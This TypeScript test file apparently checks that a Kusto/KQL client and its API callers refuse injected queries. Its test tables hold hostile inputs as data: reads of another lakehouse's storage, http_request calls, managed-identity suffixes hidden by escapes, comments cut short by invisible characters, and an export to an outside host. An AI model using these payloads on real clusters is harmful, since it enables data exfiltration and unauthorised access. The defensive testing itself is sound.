/**
 * KQL text and storage addresses in the Kusto client, and the callers that take
 * a management command from a user.
 *
 * The real Kusto client, storage check and command list run. Replaced: the
 * credential, the network, ARM, the store and item access. "Refused" is read as
 * zero token requests and zero fetches.
 *
 * What breaks these: a check after the token, an account-only storage rule, a
 * caller that does not ask for the command list, or a list applied only to
 * signed-in users.
 */
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

const h = vi.hoisted(() => ({
  session: null as any,
  token: vi.fn(async () => ({ token: 'k', expiresOnTimestamp: Date.now() + 3_600_000 })),
  net: vi.fn(),
  canWrite: false,
  item: null as any,
}));
vi.hoisted(() => { process.env.LOOM_KUSTO_CLUSTER_URI = 'https://own.eastus2.kusto.windows.net'; });
vi.mock('@/lib/auth/session', async (orig) => ({ ...(await orig<any>()), getSession: () => h.session }));
vi.mock('@/lib/azure/workspace-credential-factory', async (orig) => ({ ...(await orig<any>()), workspaceScopedCredential: () => ({ getToken: h.token }) }));
vi.mock('@/lib/azure/arm-counted-fetch', async (orig) => ({ ...(await orig<any>()), armCountedFetch: h.net }));
vi.mock('@/lib/azure/endpoint-host-inventory', () => ({ listEndpointHosts: async () => ({ hosts: ['https://listed.eastus2.kusto.windows.net'], incomplete: '' }) }));
// Who may run a schedule is covered by lib/api/__tests__/shared-service-callers.test.ts; here its owner may, so the command reaches the KQL rule.
vi.mock('@/lib/scheduler/schedule-access', async (orig) => ({ ...(await orig<any>()), mayRunJob: async () => true }));
vi.mock('@/lib/azure/rate-limiter', () => ({ enforceRateLimit: async () => null }));
vi.mock('@/lib/auth/item-access', async (orig) => ({
  ...(await orig<any>()),
  resolveItemAccessByOid: async (_s: any, id: string) => (id === 'lh1' ? { item: { id, workspaceId: 'mine' }, canWrite: h.canWrite } : null),
}));
vi.mock('@/lib/azure/lakehouse-abfss', async (orig) => ({
  ...(await orig<any>()),
  listLakehouseRootFacts: async () => [
    { id: 'lh1', lakehouseRoot: 'lakehouses/Sales--lh1', adlsContainer: 'bronze' }, { id: 'lh2', lakehouseRoot: 'lakehouses/Hr--lh2', adlsContainer: 'bronze' },
  ],
  resolveLakehouseStorage: async () => ({
    ok: true, bound: { abfss: 'abfss://bronze@lake.dfs.core.windows.net/lakehouses/Sales--lh1', container: 'bronze', root: 'lakehouses/Sales--lh1' },
  }),
}));
vi.mock('@/lib/azure/cosmos-client', async (orig) => ({
  ...(await orig<any>()),
  attachedServicesContainer: async () => ({ items: { query: () => ({ fetchAll: async () => ({ resources: [] }) }) } }),
}));
vi.mock('@/app/api/items/_lib/adx-item-scope', async (orig) => ({
  ...(await orig<any>()),
  guardAdxItemRequest: async () => ({ ctx: { item: h.item, session: h.session } }),
  resolveItemDatabase: () => 'db1',
}));
vi.mock('@/app/api/items/_lib/adx-item-db', async (orig) => ({
  ...(await orig<any>()), scopeRequestedDatabase: async () => ({ ok: true, database: 'db1' }), resolveAdxDatabaseForItem: async () => 'db1',
}));
vi.mock('@/app/api/adx/_shared', async (orig) => ({ ...(await orig<any>()), guardAdxRequest: async () => ({ ctx: { database: 'db1' } }) }));
vi.mock('@/app/api/items/_lib/item-crud', async (orig) => ({ ...(await orig<any>()), loadOwnedItem: async () => h.item }));

import { POST as CREATE_EXPORT } from '@/app/api/adx/continuous-exports/route';
import { POST as DB_QUERY } from '@/app/api/items/kql-database/[id]/query/route';
import { POST as QUERYSET_RUN } from '@/app/api/items/kql-queryset/[id]/run/route';
import { POST as SLATE_RUN } from '@/app/api/items/slate-app/[id]/query/run/route';
import { resetStorageReadCache } from '@/app/api/lakehouse/_lib/storage-read';
import { buildKqlToolRegistry } from '@/lib/copilot/kql-tools';
import { triggerRun } from '@/lib/scheduler/run-adapters';
import { triggerMonitorActivatorRule } from '../activator-monitor';
import { resetEndpointCache } from '../endpoint-host-policy';
import {
  createExternalStorageTable, createFunction, createOrAlterExternalTableDelta, executeMgmtCommand, executeQuery, executeQueryCached,
} from '../kusto-client';

const HOST = 'https://lake.dfs.core.windows.net/bronze';
const MINE = `${HOST}/lakehouses/Sales--lh1/a.csv`;
const THEIRS = `${HOST}/lakehouses/Hr--lh2/a.csv`;
const ENV = ['LOOM_BRONZE_URL', 'LOOM_SUBSCRIPTION_ID', 'LOOM_TENANT_ADMIN_OID', 'LOOM_CLOUD'];
let saved: Record<string, string | undefined>;
const nothingSent = () => {
  expect(h.token).not.toHaveBeenCalled();
  expect(h.net).not.toHaveBeenCalled();
};
const sent = () => h.net.mock.calls.map((c) => JSON.parse(c[1].body).csl as string);
const asAdmin = () => { h.session = { claims: { oid: 'admin', tid: 't1', upn: 'a' } }; };

beforeEach(() => {
  saved = Object.fromEntries(ENV.map((k) => [k, process.env[k]]));
  for (const k of ENV) delete process.env[k];
  process.env.LOOM_BRONZE_URL = HOST;
  process.env.LOOM_SUBSCRIPTION_ID = 'sub';
  process.env.LOOM_TENANT_ADMIN_OID = 'admin';
  h.session = { claims: { oid: 'member', tid: 't1', upn: 'm' } };
  h.canWrite = false;
  h.item = { id: 'i1', workspaceId: 'mine', itemType: 'x', state: {} };
  h.token.mockClear();
  h.net.mockReset().mockImplementation(async () => new Response(JSON.stringify({ Tables: [{ Columns: [{ ColumnName: 'a' }], Rows: [['1']] }] }), { status: 200 }));
  resetEndpointCache();
  resetStorageReadCache();
});
afterEach(() => { for (const k of ENV) if (saved[k] === undefined) delete process.env[k]; else process.env[k] = saved[k]; });

describe('the Kusto client', () => {
  const ext = (u: string) => `externaldata(a:string)[h@'${u}']`;
  it.each([
    ["another lakehouse's file", ext(THEIRS)],
    ['a web address', ext('https://example.com/a.csv')],
    ['a managed identity on another lakehouse', ext(`${THEIRS};managed_identity=system`)],
    ['a SAS address with a managed identity after it', ext(`${THEIRS}?sig=x;managed_identity=system`)],
    ['a named managed identity', ext(`${MINE};managed_identity=11111111-1111-1111-1111-111111111111`)],
    ['a plugin that calls a service', "evaluate http_request('https://example.com')"],
    ['a command sent as a query', '.show queries'],
  ])('refuses %s, with no token and no fetch', async (_n, kql) => {
    await expect(executeQuery('db1', kql)).rejects.toMatchObject({ body: { code: 'endpoint_refused' } });
    await expect(executeQueryCached('db1', kql)).rejects.toMatchObject({ body: { code: 'endpoint_refused' } });
    nothingSent();
  });
  const ODD: Array<[string, string]> = [
    ['a lone carriage return', '\r'], ['a line separator', '\u2028'], ['a paragraph separator', '\u2029'], ['a next-line character', '\u0085'],
    ['a zero-width space', '\u200b'], ['a Mongolian vowel separator', '\u180e'], ['a word joiner', '\u2060'],
    ['a vertical tab', '\v'], ['a form feed', '\f'], ['a null', '\0'], ['the marker of the reader', '\u0001'],
  ];
  // Breaks if a comment is read past one of these, or if one is read as part of a name.
  const TEXTS: Array<[string, (c: string) => string]> = [
    ['externaldata', (c) => `T // a${c}| union (${ext(THEIRS)})`],
    ['evaluate', (c) => `T // a${c}| evaluate http_request('https://example.com')`],
    ['a blank after evaluate', (c) => `T | evaluate${c}http_request('https://example.com')`],
    ['database()', (c) => `T // a${c}| union database${c}('other').T`],
    ['nothing else', (c) => `T |${c} take 1`],
  ];
  it.each(ODD.flatMap(([n, c]) => TEXTS.map(([t, text]) => [n, t, text(c)])))('refuses %s with %s, for everyone', async (_n, _t, kql) => {
    for (const who of ['member', 'admin']) {
      h.session = { claims: { oid: who, tid: 't1', upn: who } };
      for (const run of [executeQuery, executeQueryCached, executeMgmtCommand]) {
        await expect(run('db1', kql)).rejects.toMatchObject({ status: 400, message: expect.stringContaining('outside a string') });
      }
    }
    nothingSent();
  });
  it.each(ODD)('refuses a command after a comment that ends at %s, for everyone', async (_n, c) => {
    const cmd = `.set T <| // a${c}.show queries`;
    for (const who of ['member', 'admin']) {
      h.session = { claims: { oid: who, tid: 't1', upn: who } };
      await expect(executeMgmtCommand('db1', cmd)).rejects.toMatchObject({ status: 400 });
      const res = await DB_QUERY(new Request('https://x', { method: 'POST', body: JSON.stringify({ kql: cmd }) }) as any, { params: Promise.resolve({ id: 'i1' }) } as any);
      expect(res.status).toBe(400);
    }
    nothingSent();
  });
  it('refuses one in the query of a policy, where a space is not rewritten either', async () => {
    for (const c of ['\r', '\u2028', '\u00a0']) {
      const policy = JSON.stringify([{ Query: `T // a${c}| evaluate http_request('https://example.com')` }]);
      await expect(executeMgmtCommand('db1', `.alter table T policy update \`\`\`${policy}\`\`\``)).rejects.toMatchObject({ status: 400 });
    }
    nothingSent();
  });
  // Breaks if the text that is checked and the text that is sent differ.
  it('sends pasted spaces and byte-order marks as plain spaces, and keeps strings and rows as they are', async () => {
    await executeQuery('db1', "\ufeffT\u00a0| where a == 'x\u00a0\u200b'\u3000// caf\u00e9\r\n| take\t1");
    await executeMgmtCommand('db1', '.ingest\u00a0inline into table T <| a\u00a0b,\u200b');
    expect(sent()).toEqual(["T | where a == 'x\u00a0\u200b' // caf\u00e9\r\n| take\t1", '.ingest inline into table T <| a\u00a0b,\u200b']);
    await expect(executeQuery('db1', "\ufeffT\u00a0| evaluate\u00a0http_request('https://example.com')")).rejects.toMatchObject({ status: 403 });
  });
  // Text that the service and a plain reader of quotes would split differently.
  const READ_TWICE: Array<[string, string]> = [
    ['a directive line', `#connect "\nT | union (${ext(THEIRS)})`],
    ['a directive line with a fence', "#connect ```\nT | evaluate http_request('https://example.com') // ```"],
    ['a quote in a datetime literal', `T | where a > datetime(') | union (${ext(THEIRS)}) | where b == ' '`],
    ['a quote in a time literal', "print time (\") | evaluate sql_request('Server=x', 'select 1') | where b == \" \""],
    ['a comment mark in a typed literal', "print datetime(//) | evaluate http_request('https://example.com')\n)"],
    ['a typed literal after a letter that is not ASCII', "print \u00e9datetime(//) | evaluate http_request('https://example.com')\n)"],
    ['a tilde fence after an operator', "T | where a =~~~~ x ~~~~ | evaluate http_request('https://example.com')"],
    ['a line break in a string, with code after it', "T | where a == 'x\n| evaluate http_request(1) // '"],
    ['a line break in a string', `T | where a == 'x\n' | union (${ext(THEIRS)}) | where b == '`],
    ['a string without an end', `T | where a == 'x`],
    ['an octal step in an address', `externaldata(a:string)['${HOST}/lakehouses/Sales--lh1/\\056\\056/Hr--lh2/a.csv']`],
    ['an octal semicolon in an address', `externaldata(a:string)['${MINE}\\073managed_identity=system']`],
    ['a long Unicode escape', `externaldata(a:string)['${MINE}\\U0000003bmanaged_identity=system']`],
    ['an escape Loom does not read', `print 'a\\a'`],
  ];
  it.each(READ_TWICE)('refuses %s, for everyone', async (_n, kql) => {
    for (const who of ['member', 'admin']) {
      h.session = { claims: { oid: who, tid: 't1', upn: who } };
      for (const run of [executeQuery, executeQueryCached]) {
        await expect(run('db1', kql)).rejects.toMatchObject({ status: 400, message: expect.stringContaining('was not run') });
      }
      await expect(executeMgmtCommand('db1', `.set T <| ${kql}`)).rejects.toMatchObject({ status: 400 });
    }
    nothingSent();
  });
  it('sends typed literals, regular expressions, escapes and rows as they are', async () => {
    const queries = [
      "T | where a > datetime(2024-01-01T00:00:00Z) and b < ago(time(1h)) and g == guid(74be27de-1e4e-49d9-b579-fe0b331d3642)",
      "T | where t > todatetime('2024-01-01') | extend r = extract(@'(\\d+)', 1, s), u = '\\u0068\\x41\\t\\'x\\''",
      'T | where s =~ "it\'s # 1" // it\'s\n| project datetime_col = time_a',
      'print ```two\nlines \' " \\q```',
    ];
    for (const q of queries) await executeQuery('db1', q);
    const rows = ".ingest inline into table T <|\nit's # 1,\"x\n2,b\\q";
    await executeMgmtCommand('db1', rows);
    expect(sent()).toEqual([...queries, rows]);
  });
  it('names the character, whole', async () => {
    await expect(executeQuery('db1', 'T // \u{e0041}')).rejects.toMatchObject({ message: expect.stringContaining('U+E0041 ') });
    await executeQuery('db1', 'T // \u{1f600}');
    expect(h.net).toHaveBeenCalledTimes(1);
  });
  it('refuses the same text inside a function body or a command', async () => {
    await expect(createFunction('db1', 'F', '', ext(THEIRS))).rejects.toMatchObject({ status: 403 });
    await expect(createFunction('db1', 'F', '', "database('other').T")).rejects.toMatchObject({ status: 403 });
    await expect(executeMgmtCommand('db1', `.set T <| ${ext(THEIRS)}`)).rejects.toMatchObject({ status: 403 });
    nothingSent();
  });
  it('needs a signed-in user for a path, and none for a SAS address', async () => {
    h.session = null;
    await expect(executeQuery('db1', ext(MINE))).rejects.toMatchObject({ status: 401 });
    nothingSent();
    await executeQuery('db1', ext(`${THEIRS}?sv=1&sig=abc`));
    expect(h.net).toHaveBeenCalledTimes(1);
  });
  it('runs text that reads a lakehouse the caller can open', async () => {
    await executeQuery('db1', ext(MINE));
    await executeQuery('db1', 'T | evaluate pivot(a)');
    expect(sent()).toEqual([ext(MINE), 'T | evaluate pivot(a)']);
  });
  it('binds an external table to storage the caller can open, and an export target to one they can edit', async () => {
    const at = (p: string) => `abfss://bronze@lake.dfs.core.windows.net/lakehouses/${p}`;
    await expect(createExternalStorageTable('db1', 'E', 'a:int', at('Hr--lh2/x'), 'csv')).rejects.toMatchObject({ status: 403 });
    await expect(createOrAlterExternalTableDelta('db1', 'E', at('Sales--lh1/x'))).rejects.toMatchObject({ status: 403 });
    nothingSent();
    await createExternalStorageTable('db1', 'E', 'a:int', at('Sales--lh1/x'), 'csv');
    h.canWrite = true;
    resetStorageReadCache();
    await createOrAlterExternalTableDelta('db1', 'E', at('Sales--lh1/x'));
    expect(h.net).toHaveBeenCalledTimes(2);
  });
});

const req = (body: unknown) => new Request('https://loom.example/x', {
  method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body),
}) as any;
const ctx = { params: Promise.resolve({ id: 'i1' }) } as any;
const json = async (r: Response) => ({ status: r.status, ...(await r.json()) });
const RUNNERS: Array<[string, (kql: string) => Promise<any>]> = [
  ['a KQL database', async (kql) => json(await DB_QUERY(req({ kql, database: 'db1' }), ctx))],
  ['a KQL queryset', async (kql) => json(await QUERYSET_RUN(req({ kql, database: 'db1' }), ctx))],
  ['a Slate app', async (kql) => json(await SLATE_RUN(req({ query: { id: 'q', type: 'kql', kql, database: 'db1' } }), ctx))],
  ['the Copilot tool', async (kql) => {
    const tool = buildKqlToolRegistry().get('kql_execute')!;
    return Promise.resolve(tool.handler({ database: 'db1', kql }, {} as any)).catch((e: any) => ({ ok: false, error: e.message }));
  }],
  ['a schedule, with nobody signed in', async (kql) => {
    h.session = null;
    const r = await triggerRun({ jobKind: 'adx-command', itemRef: { workspaceId: 'mine' }, jobConfig: { database: 'db1', command: kql } } as any, { claims: { oid: 'owner' } } as any);
    // `denied` would mean the owner check stopped the run before the KQL rule.
    expect(r.denied).toBeUndefined();
    return r;
  }],
];

describe.each(RUNNERS)('a command from %s', (name, run) => {
  it('is refused when it is not on the list, or its address is not readable', async () => {
    for (const kql of ['.show queries', '// c\n.show queries', ".add database db1 admins ('aaduser=x')", `.ingest into table T (h@'${THEIRS}')`]) {
      expect(JSON.stringify(await run(kql))).toMatch(/tenant admin|lakehouse you can open|signed-in user/);
    }
    nothingSent();
  });
  // Breaks if a command is recognised by its first character: the comment sends it to the query endpoint.
  it('runs when it is on the list, on the management endpoint', async () => {
    await run('// c\n.show tables');
    expect(sent()).toEqual(['// c\n.show tables']);
    expect(new URL(h.net.mock.calls[0][0]).pathname).toBe('/v1/rest/mgmt');
  });
});

describe('a continuous export', () => {
  const create = async (location: string | null) => {
    h.net.mockImplementation(async () => new Response(JSON.stringify({ Tables: [{
      Columns: [{ ColumnName: 'TableName' }, { ColumnName: 'ConnectionStrings' }],
      Rows: [['E', JSON.stringify(location ? [location] : [])]],
    }] }), { status: 200 }));
    return json(await CREATE_EXPORT(req({ name: 'X', sourceTable: 'T', externalTable: 'E', interval: '1h' })));
  };
  const at = 'abfss://bronze@lake.dfs.core.windows.net/lakehouses/Sales--lh1/x;managed_identity=system';
  // Breaks if read access is enough: the caller can open this lakehouse but not edit it.
  it('needs edit access to the storage of its external table', async () => {
    expect((await create(at)).status).toBe(403);
    expect((await create(null)).status).toBe(400);
    expect(sent().filter((c) => !c.startsWith('.show'))).toEqual([]);
    h.canWrite = true;
    expect((await create(at)).status).toBe(200);
    expect(sent().filter((c) => c.startsWith('.create-or-alter continuous-export'))).toHaveLength(1);
  });
});

describe('an activator rule', () => {
  it('on another cluster needs a tenant admin', async () => {
    const run = () => triggerMonitorActivatorRule(
      { sourceKind: 'adx', query: 'T', adxDatabase: 'd', adxClusterUri: 'https://listed.eastus2.kusto.windows.net' }, { workspaceId: 'mine' });
    await expect(run()).rejects.toMatchObject({ status: 403, message: expect.stringContaining('needs a tenant admin') });
    nothingSent();
    asAdmin();
    await run();
    expect(new URL(h.net.mock.calls[0][0]).host).toBe('listed.eastus2.kusto.windows.net');
  });
});

describe('a tenant admin', () => {
  it('runs other commands; an address must still be on an account of the deployment', async () => {
    asAdmin();
    await RUNNERS[0][1]('.show queries');
    expect(sent()).toEqual(['.show queries']);
    const r = await RUNNERS[0][1](".export to csv (h@'https://example.com/bronze/a') <| T");
    expect(r.status).toBe(403);
    expect(h.net).toHaveBeenCalledTimes(1);
  });
});
